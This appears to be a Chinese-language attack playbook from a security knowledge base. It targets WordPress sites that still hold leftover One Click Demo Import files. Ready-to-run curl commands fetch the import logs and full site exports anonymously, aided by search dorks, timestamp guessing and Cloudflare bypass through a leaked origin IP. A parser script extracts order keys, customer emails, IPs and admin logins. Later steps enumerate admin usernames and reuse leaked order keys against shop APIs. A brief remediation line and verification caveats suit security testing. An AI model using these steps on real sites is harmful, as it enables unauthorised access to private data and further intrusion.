# One Click Demo Import（OCDI）中间文件未清理 → 导入日志 / 完整站点导出（WXR）匿名可读

## 0) 适用面与前置

- 目标为 WordPress 站点，安装并运行过 **One Click Demo Import**（OCDI，主题常捆绑）做过一次 demo 导入。
- OCDI 把导入中间文件写在 `wp-content/uploads/<YYYY>/<MM>/` 下，**导入完成后不清理**。命名固定：
  - `log_file_<YYYY-MM-DD>__<HH-MM-SS>.txt` —— 导入日志（纯文本，**正文直接列出下面三个文件的服务器绝对路径**）
  - `demo-content-import-file_<YYYY-MM-DD>__<HH-MM-SS>.xml` —— 完整 WordPress eXtended RSS（WXR）站点导出
  - `demo-widgets-import-file_<YYYY-MM-DD>__<HH-MM-SS>.json` —— 小工具/侧边栏配置
  - `demo-redux-import-file_0-<YYYY-MM-DD>__<HH-MM-SS>.json` —— 主题选项（Redux）
- Web 服务器把 `wp-content/uploads/` 当静态目录直出：**nginx 天然如此**（读不到 .htaccess）；Apache 只要没显式 deny 同样直出。
- 零前置：不需要账号、Cookie、Token、order_key。
- 核心形态：**目录列举被 403 挡住，但完整文件名直连 200**（同目录通常还躺着几个同样无鉴权的交付 txt）。

## 1) 找文件名：两条路，先走媒体索引（免字典）

### 1A) 首选：WP media 索引直接给出完整 URL（无需猜时间戳）
OCDI 会把导入日志登记成 media 记录（`post=None`），而 `/wp-json/wp/v2/media` 常常匿名可读：

```bash
T='https://<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sk -m 30 --noproxy '*' -A "$UA" \
  "$T/wp-json/wp/v2/media?mime_type=text/plain&per_page=100&_fields=id,post,date,slug,guid,title" \
  -o media.json -w '%{http_code} %{size_download}\n'
```
判据：200 + JSON 数组；`X-WP-Total` 给出总数；逐条 `title.rendered` 形如 `One Click Demo Import &#8211; log_file_2024-01-21__16-26-24`、`post=null`、`guid.rendered` 即完整可下载 URL（media 对象里的文件 URL 字段就是 guid.rendered）。
（实测该站返回 `X-WP-Total: 25` / 7711B，其中 6 条同源记录 id=18、18574–18578 指向同一个 txt —— 说明插件重复登记，也说明这条路能一次命中，不用枚举月份。）

### 1B) 兜底：按时间戳猜（目录列举通常关闭）
时间戳来源：同目录其它 demo 配图文件名/mtime；页面 HTML 里 `/wp-content/uploads/YYYY/MM/`；主题 changelog、上线时间、Wayback 首快照；搜索引擎 dork
`site:<target> inurl:demo-content-import-file`、`inurl:log_file_ inurl:/uploads/`。
拿到一次 200 后，同目录同批次用同一时间戳试齐四个文件名即可（**先打 log，它会告诉你另外三个的完整路径**）。
月份可枚举：`for m in 01 02 ... 12; do`，只看是否 200 + text/plain。

## 2) 主验证请求（零凭据）

```bash
T='https://<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
# 必须直连：走本机/平台 mitm 代理会拿到 Cloudflare "Just a moment..." 挑战页，属假阴性
CURL="curl -sk -m 30 --noproxy '*' -A $UA"

# ① 入口日志（导航器，最小体积、信息密度最高）
$CURL "$T/wp-content/uploads/2024/01/log_file_2024-01-21__16-26-24.txt" -o log.txt -D log.hdr -w '%{http_code} %{size_download} %{content_type}\n'
# ② 完整站点导出（核心）
$CURL "$T/wp-content/uploads/2024/01/demo-content-import-file_2024-01-21__16-26-24.xml" -o site.xml -w '%{http_code} %{size_download} %{content_type}\n'
# ③ 两个 JSON 中间件
$CURL "$T/wp-content/uploads/2024/01/demo-widgets-import-file_2024-01-21__16-26-24.json" -o widgets.json -w '%{http_code} %{size_download}\n'
$CURL "$T/wp-content/uploads/2024/01/demo-redux-import-file_0-2024-01-21__16-26-24.json" -o redux.json -w '%{http_code} %{size_download}\n'
```

**日志命中判据**（命中即证明插件装过且中间文件在盘）：

```
Site URL = https://<target>
Data file = /home/<user>/public_html/wp-content/uploads/2024/01/demo-content-import-file_....xml
Widget file = /home/<user>/public_html/wp-content/uploads/2024/01/demo-widgets-import-file_....json
Customizer file = not defined!
Redux files: <theme_slug> -> /home/<user>/public_html/wp-content/uploads/2024/01/demo-redux-import-file_0-....json
```

→ 一次 200 同时拿到：**服务器绝对路径（webroot 用户名）** + 三个中间文件的完整文件名。

## 3) 判活：必须做阴性对照（防"软 404 假阳性"）

WordPress 常把 404 交给主题渲染，返回 **HTTP 404 + 200KB 级 HTML 软 404 页**；个别站点甚至 200 软 404。不能只看状态码：

```bash
# 阴性对照：同目录随机名，三种后缀都打
for e in xml json txt; do
  $CURL "$T/wp-content/uploads/2024/01/zz_no_such_9f2a.$e" -o /dev/null -w "404ctrl.$e %{http_code} %{size_download}\n"
done
# 目录列举对照（区分"目录可列举"与"目录列举关闭+文件级无鉴权"）
$CURL "$T/wp-content/uploads/2024/01/" -o /dev/null -w 'dirlist %{http_code} %{size_download}\n'
```
判读：
- 真实文件：`200` + `content-type: text/xml|application/json|text/plain` + 体积与内容语义自洽（WXR 常 1–5MB，首行是 `<?xml ...?>` / `<!-- This is a WordPress eXtended RSS file ... -->`）。
- 阴性：`404` + 体积固定同量级（软 404 页，如 230KB 上下），与真实文件差两个数量级。
- 目录：常见结果 `403 / ~1.6KB`（列举被拒）而完整文件名仍 `200` ⇒ 属"目录列举保护 + 文件级无鉴权"的上传目录共性问题（与本库 kb#1733/kb#49096 同形态），不是"整个 uploads 可列"。
- 若阴性对照也 200，必须比较 body 的 md5/首行是否为 404 模板。

同批其它命名也能一起看：`demo-plugin-import-file_*`、`demo-customizer-import-file_*`、`demo-redux-import-file_1-*`、同时间戳换后缀 —— 通常 404，说明只是"部分残留"。

## 4) 排除"CDN 缓存"这个伪因

```bash
# 源站 IP 从 TLS 证书/历史 DNS/子域泄露拿；也可先看响应头 cf-cache-status
$CURL --resolve <target>:443:<ORIGIN_IP> "$T/wp-content/uploads/2024/01/demo-widgets-import-file_<ts>.json" \
  -o /dev/null -D origin.hdr -w '%{http_code} %{size_download}\n'
```
判据：源站直连同样 200 且体积一致；源站 `Server: nginx/x.y.z` 的 ETag/Last-Modified 与 CDN 侧一致、`cf-cache-status: DYNAMIC`（未缓存、透传回源）⇒ 结论成立在源站，换节点无法消除，只能删文件。

## 5) 内容审计：WXR 里到底有什么

```python
import xml.etree.ElementTree as ET, collections
NS = {'wp':'http://wordpress.org/export/1.2/', 'content':'http://purl.org/rss/1.0/modules/content/'}
root = ET.parse('site.xml').getroot()
items = root.findall('./channel/item')
print('items =', len(items))
print(collections.Counter(i.findtext('wp:post_type', default='', namespaces=NS) for i in items))
for i in items:
    if i.findtext('wp:post_type', default='', namespaces=NS) != 'shop_order':
        continue
    kv = {m.findtext('wp:meta_key', default='', namespaces=NS): (m.findtext('wp:meta_value', default='', namespaces=NS) or '')[:120]
          for m in i.findall('wp:postmeta', NS)}
    print(i.findtext('wp:post_id', default='', namespaces=NS), kv.get('_order_key'), kv.get('_billing_email'), kv.get('_customer_ip_address'))
for a in root.findall('./channel/wp:author', NS):
    print('author', a.findtext('wp:author_login', default='', namespaces=NS), a.findtext('wp:author_email', default='', namespaces=NS))
```

典型收获：post_type 分布（attachment/nav_menu_item/product/page/product_variation/shop_order/自定义 CPT）；`shop_order` 的 `_order_key`（明文）、`_billing_*`、`_customer_ip_address`、`_order_total`、`_customer_user`；`wp:author` 的 `author_login`/`author_email`（后台账号候选）；数百条 `_wp_attached_file`（上传资产磁盘路径）；`wp:status=draft|private` 的未发布内容；主题/插件与自定义 CPT 名。
顺手凭据扫描（避免误报也避免漏报）：`sk_live|pk_live|AKIA|ghp_|xox[baprs]-|BEGIN (RSA |OPENSSH )?PRIVATE KEY|DB_PASSWORD|AUTH_KEY|wp-config`。demo 导出里通常 0 命中，别硬编故事。

## 6) 诚实边界（必须自己反证的三条）

1. **订单 PII 多为 demo 占位数据**：`Jane Doe`、假地址、`payment_method=cheque`、`wc-on-hold` 且 `_customer_user=1` 与作者段同名 —— 属种子数据。判真伪看：支付方式是否真实网关、`_transaction_id` 是否非空、日期是否落在真实运营期、`_customer_user` 是否分散。
2. **泄露的 `order_key` 未必能读线上订单**：拿 `GET /wp-json/wc/store/v1/order/<id>?key=<order_key>` 复验；demo 订单常 404 `..._rest_invalid_order`。
3. **泄露的 admin 用户名未必存在**：用 Basic Auth 打 `GET /wp-json/wp/v2/users/me` 与**随机用户名做字节级对照**（随机名 → invalid_username；真实存在但口令错 → incorrect_password）。
4. **`/checkout/order-received/<id>/` 不是订单预言机**：任意 id 同体积即说明只是静态模板。

## 7) 常见失败原因（按出现频率）

| 现象 | 原因 | 处置 |
|---|---|---|
| 全是 `Just a moment...` / 403 `Cf-Mitigated: challenge` | 出口经过 mitm 代理或异国 IP | `curl --noproxy '*'` 直连；必要时 `--resolve` 钉源站 |
| `403 / 1.6KB` | 源站 nginx 黑名单拦了该后缀（常见 `.log`、`.sql`、`.bak`） | 换 `.xml`/`.json`/`.txt`；`.log` 被拦时改用 `log_file_*.txt` |
| 404 且体积 200KB+ | WordPress/主题软 404 页 | 正常阴性；与真实文件体积做量级对比 |
| 200 但 body 是首页 | 站点把所有未知 URI 重写到首页 | content-type + 首行 + 体积三重判定；随机名对照必须同样 200 且 body 相同 |
| 月份目录 404 | 时间戳猜错 / 目录已清理 / 导入在别的月份 | 先走 §1A media 索引；再枚举月份、看 uploads 下 demo 配图月份 |
| media 索引为空但文件在 | media 记录被删/未登记 | 回落 §1B 抓时间戳 |
| 只有 log 在、三个数据文件 404 | 管理员只删了 xml/json，忘删 log | 仍算有效信息泄露（绝对路径 + 文件名 + 导入流程），但不再声称能拿到 WXR |

## 8) 影响与后续利用

- 直接：全站内容/商品/页面/菜单/媒体清单，等于免费拿到站点结构与业务品类；
- 情报：服务器绝对路径（webroot 用户名）+ 后台登录名候选 + 主题与插件清单（配合 `/wp-json` 路由表定位插件版本与已知漏洞）；
- 订单面：`order_key` 是 Woo 商城订单访问的"第二凭据"，一旦命中真实订单即可串 `wc-stripe`/`wc/store` 等仅凭 order_key 鉴权的接口，必须先做 §6 的真实性反证；
- 上传目录共性：uploads 下商品交付子目录同样"目录 403 但完整文件名 200"，可顺带枚举商品交付文件（本库 kb#1017）；
- 修复：删除 `uploads/<YYYY>/<MM>/` 下 `log_file_*`、`demo-*-import-file_*`；nginx/Apache 对 `uploads` 禁用 `.xml`/`.json` 直出（`.txt` 视业务）；并清理 `/wp-json/wp/v2/media` 对这些文件的登记。

## 9) 本次实测基线（供比对，不含客户数据）

- 入口日志：`200 / 2587B / text/plain`，正文含三条绝对路径（`/home/<user>/public_html/...`）。
- 目录列举对照：`403 / 1678B`（`uploads/2024/02/` 交付目录）—— 目录拒列但同目录完整文件名 200。
- media 索引：`GET /wp-json/wp/v2/media?mime_type=text/plain&per_page=100&_fields=...` → `200 / 7711B / X-WP-Total: 25`，6 条 `One Click Demo Import – log_file_2024-01-21__16-26-24`（id=18、18574–18578，`post=null`，`guid.rendered` 同指该 txt）。
- WXR：`200 / 3,770,933B / text/xml`，652 个 `<item>`：attachment 316 / nav_menu_item 147 / product 56 / page 42 / product_variation 35 / 自定义 CPT 34 / shop_order 9 / post 8。
- widgets：`200 / 10,979B / application/json`；Redux：`200 / 17,198B / application/json`（294 键，全部 API key 为空串）。
- 阴性对照：`zz_no_such_9f2a.{xml,json,txt}` 全 404，体积 230,993–232,107B（软 404 页），与真实文件量级完全不同。
- 源站直连（`--resolve`）：三个文件全部 200 且体积与 CDN 一致；`cf-cache-status: DYNAMIC`，两侧 ETag/Last-Modified 相同 ⇒ 源站静态文件服务问题。